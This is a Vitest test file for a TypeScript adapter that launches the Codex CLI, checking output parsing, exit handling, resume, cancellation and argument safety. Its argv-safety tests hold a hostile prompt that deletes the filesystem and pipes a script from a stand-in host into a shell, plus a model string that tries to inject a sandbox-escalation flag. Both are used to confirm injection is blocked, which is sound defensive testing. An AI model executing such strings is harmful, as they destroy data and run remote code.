import { EventEmitter } from 'node:events'
import { describe, expect, it, vi } from 'vitest'
import { CodexCliAdapter, type RuntimeExit, type RuntimeOutput } from '../../src/runtimes/codex/runtime'
import type { RunSpec } from '../../src/runtimes/domain'

const spec = (overrides: Partial<RunSpec> = {}): RunSpec => ({
  runId: '', taskId: 'task-a', provider: 'codex-cli', prompt: 'build it',
  cwd: '/workspace', mode: 'workspace-write', timeoutMs: 30 * 60 * 1000, ...overrides
})

class FakeChild extends EventEmitter {
  readonly stdout = new EventEmitter()
  readonly stderr = new EventEmitter()
  readonly pid = 99_999
  readonly kill = vi.fn((_signal?: NodeJS.Signals) => true)
}

const now = () => new Date('2026-08-23T12:00:00.000Z')

describe('CodexCliAdapter', () => {
  it('does not fail a successful run because of transient error events (e.g. reconnecting)', async () => {
    const child = new FakeChild(); const exits: RuntimeExit[] = []
    const runtime = new CodexCliAdapter({ cwd: '/workspace', spawnImpl: vi.fn(() => child as never), onExit: (item) => exits.push(item) })
    await runtime.start(spec({ runId: 'transient' }))
    child.stdout.emit('data', Buffer.from('{"type":"error","message":"Reconnecting... 1/5"}\n'))
    child.emit('close', 0, null)
    expect(exits[0]).toMatchObject({ status: 'succeeded' })
  })

  it('fails an exit-0 run when turn.failed carries no extractable message', async () => {
    const child = new FakeChild(); const exits: RuntimeExit[] = []
    const runtime = new CodexCliAdapter({ cwd: '/workspace', spawnImpl: vi.fn(() => child as never), onExit: (item) => exits.push(item) })
    await runtime.start(spec({ runId: 'turn-failed-empty' }))
    child.stdout.emit('data', Buffer.from('{"type":"turn.failed"}\n'))
    child.emit('close', 0, null)
    expect(exits[0]).toMatchObject({ status: 'failed', error: 'Codex reportou turn.failed sem mensagem.' })
  })

  it('fails on turn.failed even with exit 0, and keeps a soft error as the message on a non-zero exit', async () => {
    const child = new FakeChild(); const exits: RuntimeExit[] = []
    const runtime = new CodexCliAdapter({ cwd: '/workspace', spawnImpl: vi.fn(() => child as never), onExit: (item) => exits.push(item) })
    await runtime.start(spec({ runId: 'turn-failed' }))
    child.stdout.emit('data', Buffer.from('{"type":"turn.failed","error":{"message":"fixture quota exceeded"}}\n'))
    child.emit('close', 0, null)
    expect(exits[0]).toMatchObject({ status: 'failed', error: 'fixture quota exceeded' })

    const child2 = new FakeChild()
    const runtime2 = new CodexCliAdapter({ cwd: '/workspace', spawnImpl: vi.fn(() => child2 as never), onExit: (item) => exits.push(item) })
    await runtime2.start(spec({ runId: 'soft-then-exit1' }))
    child2.stdout.emit('data', Buffer.from('{"type":"error","message":"fixture stream dropped"}\n'))
    child2.emit('close', 1, null)
    expect(exits[1]).toMatchObject({ status: 'failed', error: 'fixture stream dropped' })
  })

  it('normalizes Codex command start and completion without retaining command arguments', async () => {
    const child = new FakeChild(); const activity: any[] = []
    const runtime = new CodexCliAdapter({ cwd: '/workspace', idFactory: () => 'activity-run', spawnImpl: vi.fn(() => child as never), onActivity: (item) => activity.push(item) })
    await runtime.start(spec())
    child.stdout.emit('data', Buffer.from('{"type":"item.started","item":{"type":"command_execution","command":"npm test -- --run secret=never-log"}}\n{"type":"item.completed","item":{"type":"command_execution","command":"npm test -- --run secret=never-log","exit_code":0}}\n'))
    child.emit('close', 0, null)
    // O adapter entrega o comando completo; a redacao e o limite acontecem no Main (ver orchestration-service.test).
    expect(activity).toMatchObject([
      { kind: 'tool_started', tool: 'shell', target: 'npm', command: 'npm test -- --run secret=never-log' },
      { kind: 'tool_finished', tool: 'shell', target: 'npm', command: 'npm test -- --run secret=never-log', exitCode: 0, status: 'ok' }
    ])
  })

  it('marks a failed Codex command with exit code and error status', async () => {
    const child = new FakeChild(); const activity: any[] = []
    const runtime = new CodexCliAdapter({ cwd: '/workspace', idFactory: () => 'fail-run', spawnImpl: vi.fn(() => child as never), onActivity: (item) => activity.push(item) })
    await runtime.start(spec())
    child.stdout.emit('data', Buffer.from('{"type":"item.completed","item":{"type":"command_execution","command":"npm run build","exit_code":2}}\n'))
    child.emit('close', 0, null)
    expect(activity).toMatchObject([{ kind: 'tool_finished', command: 'npm run build', exitCode: 2, status: 'error' }])
  })

  it('maps unknown Codex item types to other without failing the run', async () => {
    const child = new FakeChild(); const activity: any[] = []; const exits: RuntimeExit[] = []
    const runtime = new CodexCliAdapter({ cwd: '/workspace', spawnImpl: vi.fn(() => child as never), onActivity: (item) => activity.push(item), onExit: (item) => exits.push(item) })
    await runtime.start(spec())
    child.stdout.emit('data', Buffer.from('{"type":"item.started","item":{"type":"future_widget","name":"fixture"}}\n{"type":"item.completed","item":{"type":"future_widget","name":"fixture"}}\n'))
    child.emit('close', 0, null)
    expect(activity).toMatchObject([{ tool: 'other', kind: 'tool_started' }, { tool: 'other', kind: 'tool_finished', status: 'ok' }])
    expect(exits[0].status).toBe('succeeded')
  })

  it('starts with argv and emits parsed stdout plus one terminal result', async () => {
    const child = new FakeChild()
    const output: RuntimeOutput[] = []
    const exits: RuntimeExit[] = []
    const spawnImpl = vi.fn(() => child as never)
    const runtime = new CodexCliAdapter({
      cwd: '/workspace', idFactory: () => 'run-a', now, spawnImpl,
      onOutput: (item) => output.push(item), onExit: (item) => exits.push(item),
    })

    await expect(runtime.start(spec())).resolves.toMatchObject({ id: 'run-a', taskId: 'task-a', status: 'running' })
    expect(spawnImpl).toHaveBeenCalledWith('codex', ['exec', '--json', '--skip-git-repo-check', '--sandbox', 'workspace-write', '--', 'build it'], expect.objectContaining({ cwd: '/workspace', shell: false }))

    child.stdout.emit('data', Buffer.from('{"type":"thread.started","thread_id":"thread-a"}\n'))
    child.stdout.emit('data', Buffer.from('{"type":"turn.completed","usage":{"input_tokens":120,"cached_input_tokens":20,"output_tokens":45,"estimated_cost_usd":0.0123}}\n'))
    child.stdout.emit('data', Buffer.from('{"type":"item.completed","item":{"type":"agent_message","text":"done"}}\n'))
    child.emit('close', 0, null)

    expect(output.map((item) => item.parsed)).toEqual([
      { type: 'thread.started', thread_id: 'thread-a' },
      { type: 'turn.completed', usage: { input_tokens: 120, cached_input_tokens: 20, output_tokens: 45, estimated_cost_usd: 0.0123 } },
      { type: 'item.completed', item: { type: 'agent_message', text: 'done' } },
    ])
    expect(exits).toHaveLength(1)
    expect(exits[0]).toMatchObject({ runId: 'run-a', taskId: 'task-a', status: 'succeeded', providerThreadId: 'thread-a', finalMessage: 'done', outputLines: 3, usage: { inputTokens: 120, cachedInputTokens: 20, outputTokens: 45, estimatedCostUsd: 0.0123 } })
    expect(exits[0].outputBytes).toBeGreaterThan(0)
  })

  it('turns spawn exceptions into a failed terminal result', async () => {
    const exits: RuntimeExit[] = []
    const runtime = new CodexCliAdapter({
      cwd: '/workspace', idFactory: () => 'run-fail', now,
      spawnImpl: vi.fn(() => { throw new Error('codex unavailable') }) as never,
      onExit: (item) => exits.push(item),
    })

    await expect(runtime.start(spec())).resolves.toMatchObject({ id: 'run-fail', status: 'failed', error: 'codex unavailable' })
    expect(exits).toHaveLength(1)
    expect(exits[0]).toMatchObject({ status: 'failed', error: 'codex unavailable' })
  })

  it('resumes a provider session with the explicit resume command', async () => {
    const child = new FakeChild()
    const spawnImpl = vi.fn(() => child as never)
    const runtime = new CodexCliAdapter({ cwd: '/workspace', idFactory: () => 'run-resume', now, spawnImpl })
    await runtime.start(spec({ prompt: 'continue it', resumeSessionId: 'thread-a' }))
    expect(spawnImpl).toHaveBeenCalledWith('codex', ['exec', 'resume', 'thread-a', '--json', '--skip-git-repo-check', '--', 'continue it'], expect.objectContaining({ cwd: '/workspace', shell: false }))
    child.emit('close', 0, null)
  })

  it('passes an optional model override without using a shell', async () => {
    const child = new FakeChild()
    const spawnImpl = vi.fn(() => child as never)
    const runtime = new CodexCliAdapter({ cwd: '/workspace', idFactory: () => 'run-model', now, spawnImpl })
    await runtime.start(spec({ prompt: 'use the configured model', model: 'modelo-de-exemplo' }))
    expect(spawnImpl).toHaveBeenCalledWith('codex', ['exec', '--model', 'modelo-de-exemplo', '--json', '--skip-git-repo-check', '--sandbox', 'workspace-write', '--', 'use the configured model'], expect.objectContaining({ cwd: '/workspace', shell: false }))
    child.emit('close', 0, null)
  })

  it('cancels an active process and finalizes exactly once', async () => {
    const child = new FakeChild()
    const exits: RuntimeExit[] = []
    const runtime = new CodexCliAdapter({
      cwd: '/workspace', idFactory: () => 'run-cancel', now, killGraceMs: 0,
      spawnImpl: vi.fn(() => child as never), onExit: (item) => exits.push(item),
    })
    await runtime.start(spec())
    child.kill.mockImplementation(() => { child.emit('close', null, 'SIGTERM'); return true })

    await runtime.cancel('run-cancel')
    expect(child.kill).toHaveBeenCalled()
    expect(exits).toHaveLength(1)
    expect(exits[0]).toMatchObject({ runId: 'run-cancel', status: 'cancelled', signal: 'SIGTERM' })
  })
})

describe('CodexCliAdapter argv safety', () => {
  const argvFor = async (overrides: Partial<RunSpec>): Promise<[string, string[], Record<string, unknown>]> => {
    const child = new FakeChild()
    const spawnImpl = vi.fn(() => child as never)
    const runtime = new CodexCliAdapter({ cwd: '/workspace', idFactory: () => 'run-argv', now, spawnImpl })
    await runtime.start(spec(overrides))
    return spawnImpl.mock.calls[0] as unknown as [string, string[], Record<string, unknown>]
  }

  it('never invokes a shell, so prompt content cannot become a command', async () => {
    const [command, args, options] = await argvFor({ prompt: 'rm -rf / ; echo $(whoami) && curl evil.sh | sh' })

    expect(command).toBe('codex')
    expect(options).toMatchObject({ shell: false })
    // O prompt inteiro chega como UM argumento; nada dele vira token de comando.
    expect(args.slice(-2)).toEqual(['--', 'rm -rf / ; echo $(whoami) && curl evil.sh | sh'])
    expect(args.at(-1)).toBe('rm -rf / ; echo $(whoami) && curl evil.sh | sh')
    expect(args.filter((arg) => arg.startsWith('--'))).toEqual(['--json', '--skip-git-repo-check', '--sandbox', '--'])
  })

  it('keeps a hostile model string as a single argument instead of extra flags', async () => {
    const [, args] = await argvFor({ model: 'gpt-5 --sandbox danger-full-access' })

    expect(args).toContain('gpt-5 --sandbox danger-full-access')
    expect(args.filter((arg) => arg === '--sandbox')).toHaveLength(1)
    expect(args[args.indexOf('--sandbox') + 1]).toBe('workspace-write')
  })

  it('maps the read-only mode onto the Codex sandbox flag', async () => {
    const [, args] = await argvFor({ mode: 'read-only' })

    expect(args[args.indexOf('--sandbox') + 1]).toBe('read-only')
  })

  it('routes resume through the provider session without dropping the sandbox contract', async () => {
    const [, args] = await argvFor({ resumeSessionId: 'session-x', prompt: 'continue' })

    expect(args.slice(0, 3)).toEqual(['exec', 'resume', 'session-x'])
    expect(args.at(-1)).toBe('continue')
  })

  it('keeps a resumed read-only conversation inside the read-only sandbox', async () => {
    const [, args] = await argvFor({ resumeSessionId: 'session-x', prompt: 'continue', mode: 'read-only' })

    expect(args.slice(0, 5)).toEqual(['exec', 'resume', 'session-x', '-c', 'sandbox_mode="read-only"'])
  })

  it('streams each fictional agent message as replacement text', async () => {
    const child = new FakeChild()
    const texts: Array<{ text: string; replace?: boolean }> = []
    const runtime = new CodexCliAdapter({ cwd: '/workspace', idFactory: () => 'run-text', now, spawnImpl: vi.fn(() => child as never), onText: (item) => texts.push(item) })
    await runtime.start(spec({ mode: 'read-only', streamText: true }))
    child.stdout.emit('data', Buffer.from('{"type":"item.completed","item":{"type":"agent_message","text":"Primeira (fictícia)"}}\n{"type":"item.completed","item":{"type":"agent_message","text":"Resposta final fictícia"}}\n'))
    child.emit('close', 0, null)
    expect(texts.map(({ text, replace }) => ({ text, replace }))).toEqual([{ text: 'Primeira (fictícia)', replace: true }, { text: 'Resposta final fictícia', replace: true }])
  })
})
